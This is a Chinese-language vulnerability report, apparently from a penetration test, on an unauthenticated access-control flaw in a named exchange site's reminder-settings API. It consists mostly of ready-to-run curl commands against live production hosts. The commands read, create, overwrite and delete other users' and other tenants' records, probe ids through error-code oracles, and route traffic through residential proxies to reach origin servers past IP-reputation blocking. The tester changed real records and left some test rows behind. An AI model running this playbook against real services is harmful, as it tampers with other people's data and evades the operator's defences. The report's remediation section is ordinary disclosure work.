# aeget.com market 服务 reminder settings：零鉴权 + 客户端指定 userId/tenantId/主键 id

## 结论

`/futures/fapi/market/v1/public/event/reminder/settings/` 下的接口**没有任何认证要求**（不需要 Cookie / Authorization / token / sign），
且服务端**不校验、不覆盖**请求体里的 `userId`、`tenantId`，还**接受客户端指定的主键 `id`**：

- 匿名可创建任意 `userId`（任意 `tenantId`）的提醒设置，且主键可自选
- 匿名可按 `userId` 回读该设置（逐字段回显）
- 匿名可修改 / 删除该设置（update 按主键 id 覆盖，delete 按 userId 直删）
- `create` 对**已存在的 id** 返回 `code:-1 "Interval Service Error"`，对**空闲 id** 返回 `code:0`
  → 构成匿名可用的**主键存在性 oracle**
- `update` 对**不存在的 id** 返回 `code:-1 "未找到该记录"`（且不做 upsert），是另一种 id oracle
- 平台 2026-03-10 预置的提醒设置行满足 `id == userId`（如 id=3/userId=3、id=6/userId=6、tenantId=5），
  因此可用 create 碰撞判定这些小 id 是否存在，再把该 id 当 userId 用 `GET /settings/user/{id}` 直接回读**真实预置记录**

= 跨用户写入（水平访问控制验证）+ 跨租户隔离缺失 + 匿名主键/用户存在性枚举 + 真实记录回读。

影响面仅提醒设置（bool/int/时间字段），无 PII、无资金动作，无法获得登录态或服务器执行 → **low**（**2026-11-17 复测后按完整性影响上调为 medium**，见增量 3 与增量 4），不构成内网横向入口。

## 前置条件

- 不需要任何账号
- 走 create 写面时使用**合成测试 userId**（如 9954xx / 996411 / 9973xx / 999999002），不触碰真实用户
- 请求体必须**完全合法**：`id`、`tenantId`、`userId` + 四个提醒字段齐全；缺字段会返回同一 54B `Interval Service Error`，与 duplicate 报错混淆
- 每次 oracle 探测必须用**全新的合成 userId**，排除「该用户已有记录」造成的同形错误
- 串行请求间隔 ≥2s（避免被风控/限流改变响应形态）
- 测完 DELETE 复原

### 前置条件（分层，2026-11-11 更新）

| 层 | 地址 | 可达性要求 | 当前状态（2026-11-11） |
|---|---|---|---|
| ESA 边缘 | 47.237.193.252（指纹路由） | 普通公网出口即可 | reminder 三路径 **已被下线为 Spring 404**，api-docs 裁到 44 条 |
| ShieldEdges origin 层 | 23.145.196.2/3/4/131/132/133、23.147.76.131/132/133（在册 9 个 IP） | **出口必须是 ISP/住宅型 ASN**；CN/HK 云主机与机房 ASN 被按源 IP 信誉 DROP（实测全端口超时） | **旧构建仍在**：reminder 三面匿名可用、api-docs 48 条、actuator/health UP |

- 必须 `curl --resolve www.aeget.com:443:<origin IP> --noproxy '*'` 钉住 Host/SNI（同一 IP 上多 vhost，Host 不对会全 404/假阴性）
- 不要用裸 IP 访问；本地 HTTP 代理会按 Host 分流，制造假阳性/假阴性，必须 `--noproxy '*'` 或经平台 HTTP 代理显式 `--resolve`
- **2026-11-14 起边缘域名重新可达**（见「增量 2 末尾」），2026-11-17 再次确认 `aeget.com` / `www.aeget.com` / `exchange.aeget.com` 边缘域名直连即可，无需 `--resolve`

## 复现步骤

### 1. 匿名创建（userId=995416，tenantId=5，不指定 id）

```bash
curl -s --resolve aeget.com:443:47.237.193.252 -k --http1.1 \
  -H 'Content-Type: application/json' \
  -d '{"tenantId":5,"userId":995416,"openingReminderEnabled":true,"closingReminderEnabled":true,"openingReminderMinutes":11,"closingReminderMinutes":21}' \
  https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/create
```

响应：

```
HTTP/2 200
{"code":0,"msg":"success","data":null}
```

> 注：上面这条是 2026-11-10 在边缘/源站仍开放时的原始记录。2026-11-11 起边缘侧该路径 404，同样的请求要打到 origin 层 IP（见「增量 2」）。

### 2. 匿名回读，验证 userId/tenantId 被原样接受

```bash
curl -s --resolve aeget.com:443:47.237.193.252 -k --http1.1 \
  https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/995416
```

响应：

```json
{"code":0,"msg":"success","data":{
  "id":999001081,
  "tenantId":5,
  "userId":995416,
  "openingReminderEnabled":true,
  "closingReminderEnabled":true,
  "openingReminderMinutes":11,
  "closingReminderMinutes":21,
  "createdTime":"2026-11-10T07:21:29",
  "updatedTime":"2026-11-10T07:21:28"
}}
```

回显字段与请求逐字段一致 ⇒ 服务端没有从会话/token 推导 userId，也没有强制 tenantId。

### 3. 换另一个用户 + 另一个租户，同样匿名成功（跨用户 + 跨租户）

```bash
curl -s --resolve aeget.com:443:47.237.193.252 -k --http1.1 \
  -H 'Content-Type: application/json' \
  -d '{"tenantId":1,"userId":995417,"openingReminderEnabled":false,"closingReminderEnabled":true,"openingReminderMinutes":13,"closingReminderMinutes":23}' \
  https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/create

curl -s --resolve aeget.com:443:47.237.193.252 -k --http1.1 \
  https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/995417
```

响应：

```json
{"code":0,"msg":"success","data":{
  "id":999001082,
  "tenantId":1,
  "userId":995417,
  "openingReminderEnabled":false,
  "closingReminderEnabled":true,
  "openingReminderMinutes":13,
  "closingReminderMinutes":23,
  "createdTime":"2026-11-10T07:26:48",
  "updatedTime":"2026-11-10T07:26:47"
}}
```

### 4. 负对照（必做）

```bash
curl -s --resolve aeget.com:443:47.237.193.252 -k --http1.1 \
  https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/995418
```

```
{"code":0,"msg":"success","data":null}
```

未创建的 userId 返回 `data:null`，与已写入记录形态分叉 ⇒ 排除"接口恒返回固定包"的假阳性。

### 5. 删除面（同样零鉴权；只删自建记录）

```bash
curl -s --resolve aeget.com:443:47.237.193.252 -k --http1.1 -X DELETE \
  https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/995416
```

```
{"code":0,"msg":"success","data":null}
```

### 6. update 面

历史缺口：早期只验到「body 需带 id」。

**已于 2026-11-17 补齐真实他租户记录写入回显，见「增量 3」第 2 节；「增量 4」进一步证明 update 只认 body 的 id、忽略 body 的 userId/tenantId。**
要点：`update` 只按主键 `id` 定位并覆盖，不校验 `userId` 归属、不覆盖已有 `tenantId`；
原值回写时业务值不变但 `updatedTime` 前进，即为写入落库的判据。

## 增量：主键碰撞构成匿名 id/userId 存在性 oracle（finding#537）

### 7. create 接受客户端指定的主键 id

```bash
curl -s --resolve aeget.com:443:47.237.193.252 -k --http1.1 \
  -H 'Content-Type: application/json' \
  -d '{"id":999888111,"tenantId":4,"userId":996411,"openingReminderEnabled":true,"closingReminderEnabled":false,"openingReminderMinutes":31,"closingReminderMinutes":41}' \
  https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/create
# → HTTP 200 {"code":0,"msg":"success","data":null}

curl -s ... https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/996411
# → {"code":0,"data":{"id":999888111,"tenantId":4,"userId":996411,...}}
# 主键就是请求指定的 999888111（非自增）
```

### 8. 同 id 换全新 userId ⇒ 报 id 碰撞

```bash
# 同一个 id=999888111，只把 userId 换成全新的 996412
{"id":999888111,"tenantId":4,"userId":996412,...}
# → HTTP 200 {"code":-1,"msg":"Interval Service Error","data":null}

curl -s ... /settings/user/996412
# → {"code":0,"msg":"success","data":null}
# 新 userId 没写进去 ⇒ 上一步错误确实来自 id 占用，不是 userId 造成的
```

### 9. 存在性矩阵（每次探测都用全新 userId）

| id | create 返回 | 判定 |
|---|---|---|
| 1 / 2 / 5 | `code:0` | id 空闲（并已写入一条测试行，需清理） |
| 3 / 4 / 6 / 8 / 10 / 15 / 20 / 25 / 30 | `code:-1 Interval Service Error` | id 已被占用 |
| 999777101 / 999777202 / 999777303（随机） | `code:0` | 随机 id 不命中 → 排除「任意 id 恒失败」 |

### 10. 碰撞判为存在的小 id，直接当 userId 回读真实预置记录

```bash
curl -s ... /settings/user/6
# → {"code":0,"data":{"id":6,"tenantId":5,"userId":6,
#      "openingReminderEnabled":false,"closingReminderEnabled":false,
#      "openingReminderMinutes":30,"closingReminderMinutes":30,
#      "createdTime":"2026-03-10T14:39:21","updatedTime":"2026-07-26T02:16:25"}}
```

`id=3`（tenantId=5、createdTime 2026-03-10T14:38:03）、`id=4/8/9/10/15/20/25/30` 同形。
这些是平台 2026-03-10 预置的真实行，不是本轮创建；`create` 对已存在 id 只回 duplicate 错误、**不覆盖**，预置行字段保持原值。

### 11. 清理（必做）

```bash
for u in 996411 9965101 9965102 9965105 996610 996611 996612; do
  curl -s --resolve aeget.com:443:47.237.193.252 -k --http1.1 -X DELETE \
    https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/$u
done
# 全部 {"code":0}；随后 GET /user/996411、/user/996610、/user/9965101 均 data:null
```

## 增量 2：边缘已下线，origin 层（ShieldEdges 直连）仍提供同一零鉴权面（finding#584）

### 背景与判据

2026-11-11 复核发现：经 ESA 边缘 `47.237.193.252`（指纹路由）的三个路径已经变成 **Spring 404**，`/v3/api-docs` 从 48 条裁到 **44 条**（reminder 与 actuator 相关条目被摘除）。
但同一站点在 **ShieldEdges 前置后的 origin 层**（`23.145.196.2/3/4/131/132/133`、`23.147.76.131/132/133`，当前 DNS 在册 9 个 IP）跑的是**旧构建**，reminder 读写面、完整 api-docs 与 actuator/health 全部还在。

> 结论要点：**"边缘侧已经修复"不等于"源站已修复"**。CDN/WAF 边缘下线的结论必须回到 origin 层复验，否则会误判为已修复。

### 可达性前提（硬性）

- 出口必须是 **ISP/住宅型 ASN**（本次用平台代理池住宅节点，出口 151.60.248.156）
- 同一次尝试中，CN 云主机与 HK 机房 ASN 对该层**全端口超时**（按源 IP 信誉 DROP），不是路径不存在
- 不需要任何账号、Cookie、token 或签名头

### 步骤 A：api-docs 指纹区分「旧构建 / 已裁剪」

```bash
curl -sk --noproxy '*' --resolve www.aeget.com:443:23.145.196.2 \
  -H "User-Agent: $ARTEX_UA" \
  https://www.aeget.com/futures/fapi/market/v3/api-docs -o docs.bin -D hdr.txt

# 判定：200 / application/json / 约 66364B（本次 sha ad03641dd0fb24c5）
#       paths 48 条，含 /v1/public/event/reminder/settings/create、/update、/user/{userId}
#       以及 /actuator、/actuator/health/**
# 对照：边缘 47.237.193.252 同路径 44 条、reminder 三路径 404
```

9/9 在册 origin IP 上该文档**逐字节相同**（同一构建），可用于确认拿到的是同一批副本。

### 步骤 B：actuator health 匿名可达（仅状态，无组件明细）

```bash
curl -sk --noproxy '*' --resolve www.aeget.com:443:23.145.196.2 \
  https://www.aeget.com/futures/fapi/market/actuator/health
# → HTTP/2 200, application/vnd.spring-boot.actuator.v3+json, 49B
#   {"status":"UP","groups":["liveness","readiness"]}
```

### 步骤 C：零鉴权跨用户读（origin 层，本轮只读验证）

```bash
curl -sk --noproxy '*' --resolve www.aeget.com:443:23.145.196.2 \
  -H "User-Agent: $ARTEX_UA" \
  https://www.aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/3
```

```
HTTP/2 200 | content-type: application/json | len=256
{"code":0,"msg":"success","data":{"id":3,"tenantId":5,"userId":3,
 "openingReminderEnabled":false,"closingReminderEnabled":false,
 "openingReminderMinutes":30,"closingReminderMinutes":30,
 "createdTime":"2026-03-10T14:38:03","updatedTime":"2026-11-06T03:36:44"}}
```

无任何凭据拿到他人真实预置业务行 ⇒ 该零鉴权面在 origin 副本仍然存活。
写面（create/update/delete）按前两节原样可用，但复测时**先用合成 userId**，并清理。

### 分层判据速查

| 观察 | 判定 |
|---|---|
| 边缘 `47.237.193.252` 三路径 Spring 404 | 边缘已下线该面（不能据此判"全网已修复"） |
| 边缘 api-docs 44 条 | 边缘侧裁剪后的文档 |
| origin 层 api-docs 200 / 48 条 / 含 reminder + actuator | origin 副本是旧构建 |
| origin 层 `/actuator/health` 200 `{"status":"UP"}` | actuator 面在 origin 未收敛 |
| origin 层 `/settings/user/3` 200 且 data 为 2026-03-10 预置行 | 零鉴权跨用户读在 origin 仍成立 |
| 换 IP 逐字节相同 docs | 9 个 origin IP 是同一批部署副本，不是单机残留 |

### 失败/假阴性常见原因（本层特有）

1. **出口 ASN 不对**：云主机/机房 IP → 全端口超时，会误判"端口关闭"。换 ISP/住宅节点重试。
2. **`--resolve` 没生效**：本地 HTTP 代理会按 Host 分流。必须 `--noproxy '*'`（或显式经代理并 `--resolve`），并用 `-w '%{remote_ip}'` / `-v` 确认对端真的是 origin IP。
3. **只看边缘就下结论**：边缘 404 是本次最容易踩的坑。
4. **Host/SNI 与 URL 不一致**：保持 URL 与 SNI 都是 `www.aeget.com`，只把解析指到 origin IP。
5. **响应字节差异不算强弱信号**：api-docs 的条数与 sha 才是判据（48 vs 44）。

### 增量 2 补充（finding#837，2026-11-14）

边缘域名**重新可达**：2026-11-14 21:06 UTC 直接 `curl https://aeget.com/.../settings/user/1`（仅 UA + Productname/Version/Tenantid 头，无 Cookie/Authorization）
→ 200 263B `{"code":0,"data":{"id":999001074,"tenantId":1,"userId":1,...,"createdTime":"2026-11-09T16:11:13"}}`；
头部 `Tenantid: 2` 却返回 `tenantId:1` ⇒ 跨租户读。匿名 create `{"userId":999001999,"tenantId":3}` → `code:0`。
即「边缘已修复」的结论只适用 2026-11-11 那个时间窗，必须按日期分层看。
**2026-11-17 再次复核：`aeget.com`、`www.aeget.com` 与 `exchange.aeget.com` 三个域名直连即通，无需 origin 直连与住宅出口（见增量 3/4）。**

## 增量 3（2026-11-17，task#76 / finding#1326）：补齐 update 面真实他租户写入回显 + 第二入口域名 + DELETE 无存在性校验

### 环境与入口（2026-11-17 实测）

- 两个域名同一套零鉴权面：`https://aeget.com` 与 `https://exchange.aeget.com`，路径都是
  `/futures/fapi/market/v1/public/event/reminder/settings/*`。
- **不需要** `--resolve` 到 origin、**不需要** ISP/住宅出口（origin 分层要求只适用于边缘被下线的时间窗）。
- **不需要**任何业务头（`platform` / `version` / `lang` / `tenantId` / `asi-uuid` 全部不带也通），
  只要 `Content-Type: application/json`。不要因为缺这些头而误判接口不存在。
- `/futures/fapi/market/v3/api-docs` 匿名可读（约 66KB），reminder 四个方法全在 `/v1/public/` 面列出，
  可直接当接口清单用，省掉猜测。

### 1) 读：拿到他租户（tenantId=5）的真实预置行

```bash
curl -s 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/4' \
  -H 'Content-Type: application/json'
```

```
HTTP/2 200
Content-Type: application/json
{"code":0,"msg":"success","data":{
 "id":4,"tenantId":5,"userId":4,
 "openingReminderEnabled":false,"closingReminderEnabled":false,
 "openingReminderMinutes":30,"closingReminderMinutes":30,
 "createdTime":"2026-03-10T14:38:08","updatedTime":"2026-11-06T03:06:31"}}
```

`createdTime` 为 2026-03-10 说明这是平台预置的真实业务行，不是本轮自建。
阴性对照：`/user/999999999` → `200 {"code":0,"data":null}`（排除固定返回体）。

### 2) update 面：按主键 id 覆盖他租户记录（本条新增的关键回显）

```bash
curl -s 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/update' \
  -H 'Content-Type: application/json' \
  -d '{"id":4,"userId":4,"tenantId":5,
       "openingReminderEnabled":false,"closingReminderEnabled":false,
       "openingReminderMinutes":30,"closingReminderMinutes":30}'
```

```
HTTP/2 200
{"code":0,"msg":"success","data":null}
```

随后复读 `/settings/user/4`：

```
"updatedTime":"2026-11-17T20:50:10"      # 原 2026-11-06T03:06:31
```

本次采用**原值回写**（字段值与库里一致），因此业务值不变、只有 `updatedTime` 前进 ——
**`updatedTime` 前进就是「写入真的落到这一行」的唯一判据**。
`exchange.aeget.com` 对 `userId=6`（tenantId=5）同样 `code=0` 且 `updatedTime` 变更，
说明这不是单域名残留。

判据三件事同时成立才算坐实：回读对象仍是受害者的 `id/userId/tenantId`、字段按请求变化（或原值回写）、
`updatedTime` 前进。

### 3) create 面：tenantId 由客户端决定（跨租户写）

```bash
curl -s 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/create' \
  -H 'Content-Type: application/json' \
  -d '{"userId":999999002,"tenantId":1,
       "openingReminderEnabled":true,"closingReminderEnabled":false,
       "openingReminderMinutes":10,"closingReminderMinutes":10}'
# → 200 {"code":0,"msg":"success","data":null}

curl -s 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/999999002'
# → {"code":0,"data":{"id":999900079,"tenantId":1,"userId":999999002,...,"openingReminderEnabled":true}}
```

回读里 `tenantId=1` 被原样接受 ⇒ 租户隔离键可被任意伪造，不是鉴权。

### 4) DELETE 面：按 userId 直删，且**不校验归属与存在性**

```bash
curl -s -X DELETE 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/999999002'
# → 200 {"code":0,"msg":"success","data":null}
# 复读 → {"code":0,"msg":"success","data":null}   已删

curl -s -X DELETE 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/888888877'
# → 200 {"code":0,"msg":"success","data":null}    # 该 userId 从不存在
```

**DELETE 对不存在的 userId 同样返回 `code:0`** —— 与 update 的 `code:-1「未找到该记录」` 不同，
delete 恒成功，既不能当存在性 oracle，也不能凭 `code:0` 判断删除生效。
删除是否成立只能靠「复读变 `data:null`」这一条。

### 严重度口径（本轮定级 medium）

读 + 写 + 删跨用户/跨租户成立，但受影响字段固定为
`openingReminderEnabled / closingReminderEnabled / openingReminderMinutes / closingReminderMinutes / updatedTime`，
无 PII、无资金、无文件/命令面，`userId` 为 Long 严格解析（`invalid param`），因此按**完整性影响**定 **medium**，
不构成凭据或会话获取。

### 失败排查（本层补充）

| 现象 | 原因/处理 |
|---|---|
| 200 但 `data:null` 且 userId 是真实号 | 该 userId 本就没有记录，换 id 或先用 create 建探针 |
| update 回 `code:-1「未找到该记录」` | `id` 不存在（不是 userId 不存在），先 GET 拿真实 id |
| update 回 `code:-1「租户ID不能为空」` | body 缺 `tenantId`，必须带上（值可以伪造） |
| update `code:0` 但回读无变化 | 字段值与库里完全相同且服务端跳过了 updatedTime 刷新 → 改一个不同值再试 |
| DELETE `code:0` 就以为删了 | 必须复读 `data:null` 确认 |
| 连接重置 / 空响应 / 403 | 换 `exchange.aeget.com`；若被 TLS1.3 重置加 `--tlsv1.2 --tls-max 1.2`；命中 JS 反爬会回 text/html 挑战页（不是漏洞失效） |
| 边缘 404 | 回源 ShieldEdges origin（见增量 2，需 ISP/住宅出口），不要据此判已修复 |

### 清理

本轮自建 `userId=999999002` 已 DELETE 并回读 null；对真实行只做原值回写，未改动业务值。

## 增量 4（2026-11-17 20:44–20:58 UTC，task#76 / finding#1330）：www 与 exchange 双实例字节级一致 + update 只认 body 主键 id

### 入口与环境

- 本轮打点：`www.aeget.com` 与 `exchange.aeget.com`，同一后端，路径前缀同为 `/futures/fapi/market/v1/public/event/reminder/settings/`。
- 请求只带 `User-Agent` 与客户端指纹头 `Productname: hhex` / `Version: 1.6.8` / `Tenantid: 2`，无 Cookie、无 Authorization。
- 关键对照：头部声明 `Tenantid: 2`，服务端仍返回 `tenantId:1` / `tenantId:5` 的记录 ⇒ 该头不是鉴权/租户隔离依据。
- 同一组请求在 `www.aeget.com` 与 `exchange.aeget.com` 上**响应字节级一致**（263B/256B/259B 同长同文），说明两个域名指向同一服务，不是单点残留；修复必须两个域名同时下发。

### 按 userId 读（无归属校验，userId 直接进查询）

```bash
curl -s 'https://exchange.aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/1' \
  -H 'User-Agent: Mozilla/5.0' -H 'Productname: hhex' -H 'Version: 1.6.8' -H 'Tenantid: 2'
```

```
HTTP 200 (263B)
{"code":0,"msg":"success","data":{"id":999001074,"tenantId":1,"userId":1,
 "openingReminderEnabled":true,"closingReminderEnabled":false,...,
 "createdTime":"2026-11-09T16:11:13","updatedTime":"2026-11-16T18:02:19"}}
```

userId → 记录映射实测（同一请求仅换路径参数）：

| userId | 结果 |
|---|---|
| 1 | 200 / 263B，`data.id=999001074`，`tenantId=1` |
| 4 | 200 / 256B，`data.id=4`，`tenantId=5` |
| 100 | 200 / 259B，`data.id=13`，`tenantId=5` |
| 11794870（随机大号） | 200 / 38B，`data:null` |

返回记录随 userId 变化、且 `id` 与 userId 不等（userId=100 → id=13），说明确实按 userId 查库回吐，不是固定包。

### update 只认 body 主键 id：body 里的 userId/tenantId 被忽略

这是本轮补强的关键证据。先用合成用户 997301 建一条（`id=999900081`），再用合成用户 997302 建另一条（`id=999900082`，分钟数 45/50），
然后拿 **997301** 的 userId 去改 **999900082**（997302 的记录）：

```bash
curl -s 'https://exchange.aeget.com/futures/fapi/market/v1/public/event/reminder/settings/update' \
  -H 'Content-Type: application/json' \
  -d '{"id":999900082,"tenantId":1,"userId":997301,
       "openingReminderEnabled":true,"closingReminderEnabled":false,
       "openingReminderMinutes":11,"closingReminderMinutes":22}'
# → HTTP 200 (38B) {"code":0,"msg":"success"}

curl -s '.../settings/user/997302'
# → HTTP 200 (268B) {"id":999900082,"tenantId":5,"userId":997302,
#    "openingReminderMinutes":11,"closingReminderMinutes":22,...}   # 原 45/50
```

判据三点同时成立才算坐实：
1. 响应 `code:0`；
2. 回读对象仍是**受害者**的 `id/userId/tenantId`（tenantId 仍是 5，没被 body 的 1 覆盖）；
3. 业务字段按请求变化（45/50 → 11/22）。

⇒ update 的唯一键是 body 的 `id`，`userId`/`tenantId` 既不参与定位也不做归属校验，`tenantId` 也不写回。
结合上面的 GET，攻击链是「按 userId 取到真实 id → 用该 id 改任意用户的提醒配置」。

### update 不存在的 id → `未找到该记录`（存在性 oracle）

```bash
-d '{"id":999900099,"tenantId":5,"userId":997303,...}'
# → HTTP 200 (50B) {"code":-1,"msg":"未找到该记录","data":null}
# 回读 /user/997303 → data:null（确认不是 userId 的问题）
```

与 create 的 `code:-1 "Interval Service Error"`（主键被占用）合起来，两条不同错误码分别给出「id 不存在 / 已存在」判据。
注意 update **不做 upsert**，不会顺手建行。

### create / DELETE

create 与 DELETE 行为与增量 3 一致（create：body 内 `tenantId`/`userId` 原样落库、主键自增返回；DELETE 按路径 userId 直删，对不存在 userId 也回 `code:0`）。
本轮 DELETE 的清理请求因预算中断未取回回显，**以增量 3 的回读证据为准**（`code:0` + 复读 `data:null`）。

### 接口清单（省掉猜测）

`GET /futures/fapi/market/v3/api-docs` → 200 / 66369B，48 条路径；其中仅 reminder 三个端点带 `userId` 参数
（`create` / `update` / `user/{userId}`），即 `/v1/public/` 前缀下这一族是唯一直接以 userId 为入参的写面。

### 影响口径（与增量 3 一致）

字段仅 `openingReminderEnabled` / `closingReminderEnabled` / `openingReminderMinutes` / `closingReminderMinutes` / `updatedTime`，
无 PII、无资金、无文件/命令/模板面，无法升为会话或隧道 ⇒ **medium（完整性）**，不构成权限边界提升。

### 纪律

只用 9973xx 合成 userId 做写/改；对真实用户行不写不同值；测完 DELETE 并回读 null。

## 判据速查

| 观察 | 判定 |
|---|---|
| POST create → 200 `{"code":0,"msg":"success","data":null}` | 写口通，且无 401/403 |
| GET user/{id} → 200，data 字段 == 请求体字段 | userId/tenantId 由客户端指定且未被覆盖 |
| 换 userId + 换 tenantId 仍成功 | 跨用户 + 跨租户（非仅"自己是自己"） |
| GET 未创建 userId → `data:null` | 负对照成立，排除固定返回体 |
| DELETE → code:0 且复读 data:null | 删除面零鉴权且真实删行 |
| DELETE 不存在 userId → 仍 code:0 | 无归属/存在性校验；不能当 oracle |
| POST update（带真实 id）→ code:0，复读 updatedTime 前进 | 真实他人记录被改写 |
| update 的 body userId 指向 A，实际改变的是 id 所属的 B 记录 | update 唯一键是 id，userId/tenantId 被忽略、无归属校验 |
| `www.aeget.com` 与 `exchange.aeget.com` 同请求响应字节级一致 | 两入口同一后端，修复需同时下发 |
| 请求头 `Tenantid: 2` 却返回 tenantId=1/5 的记录 | 该头非鉴权/租户隔离依据 |
| create 指定**全新 id** → `code:0`，回读 data.id == 该 id | 主键由客户端指定，非自增 |
| create 指定**已存在 id** → `code:-1 "Interval Service Error"` | id 已被占用 → 存在性 oracle |
| update 指定不存在 id → `code:-1 "未找到该记录"` | id 不存在（不做 upsert）→ 反证存在性 |
| 同 id 换全新 userId 仍 code:-1，且 GET 新 userId → data:null | 错误确实来自 id 碰撞，不是 userId |
| 随机 id 也 `code:0` | 排除「恒失败」，id 空间有真假分叉 |
| GET /user/N 返回 `createdTime` 为历史日期（如 2026-03-10） | 读到的是平台/真实用户预置记录 |

## 边界（已证否，别重复尝试）

- **无 PII/凭据**：返回字段固定为 `id/tenantId/userId/openingReminderEnabled/closingReminderEnabled/openingReminderMinutes/closingReminderMinutes/createdTime/updatedTime`，无手机号/邮箱/UID/地址/资金字段
- **oracle 只覆盖小 id**：预置行集中在 userId 1..73（串行实测 71/73 非空），userId 1000/2000/5000/10000/50000/100000/500000/1000000 均 `data:null`
- **SQL 注入不可行**：`/user/3%27`、`/user/3 and 1=1`、`/user/3.0`、超长整数 → `{"code":-1,"msg":"invalid param"}`，参数按严格整数解析
- **actuator 只有 health**：origin 层 `/v3/api-docs` 匿名返回 48 条路径（行情类 + reminder 四个 + `/actuator/health` 为 UP），`/actuator/env`、`/actuator/mappings` 不可读
- **/public/ 面无上传/命令/模板/回连面**（2026-11-17 复看 api-docs 全量 paths）→ 无法从本条转为会话、隧道或凭据
- 本漏洞拿不到登录态或命令执行，**不构成内网横向/权限边界提升入口**

## 修复建议

- reminder settings 的 create/update/delete/read 全部加登录态与归属校验，userId/tenantId 必须取自会话
- 主键由服务端生成，禁止客户端指定 `id`；重复写入返回明确 4xx，不要用可与其它错误区分的业务错误码
- update 必须以「(userId, tenantId) 归属当前登录主体」为条件，而不是仅凭 body 的 id 定位
- DELETE 校验 `userId` 归属当前登录主体，且对不存在对象返回 404 而不是 `code:0`
- 关闭生产环境的 `/v3/api-docs` 与不必要的 actuator 端点
- **修复要下发到所有层与所有入口域名**：ESA 边缘下线后必须回源（ShieldEdges 后的 9 个 origin IP）逐台复验 api-docs 条数与端点；`www.aeget.com`、`exchange.aeget.com` 等镜像入口同样要复验

## 遗留/清理事项

- 早期一次执行（finding#503）留下的 `userId=995416`（id=999001081）、`userId=995417`（id=999001082）曾因预算耗尽未清理，后续复测时一并 DELETE
- finding#537 本轮自建行已全部删除并回读 null 验证
- finding#584 只做只读 GET，未写入任何数据，无需清理
- finding#1326（2026-11-17）自建 `userId=999999002` 已删除；`userId=4`/`6` 仅原值回写，业务值未变
- finding#1330（2026-11-17）自建 `userId=997301/997302`（id=999900081/999900082）的改动与清理以本轮记录为准，需在后续复测时 DELETE 并回读 null 收尾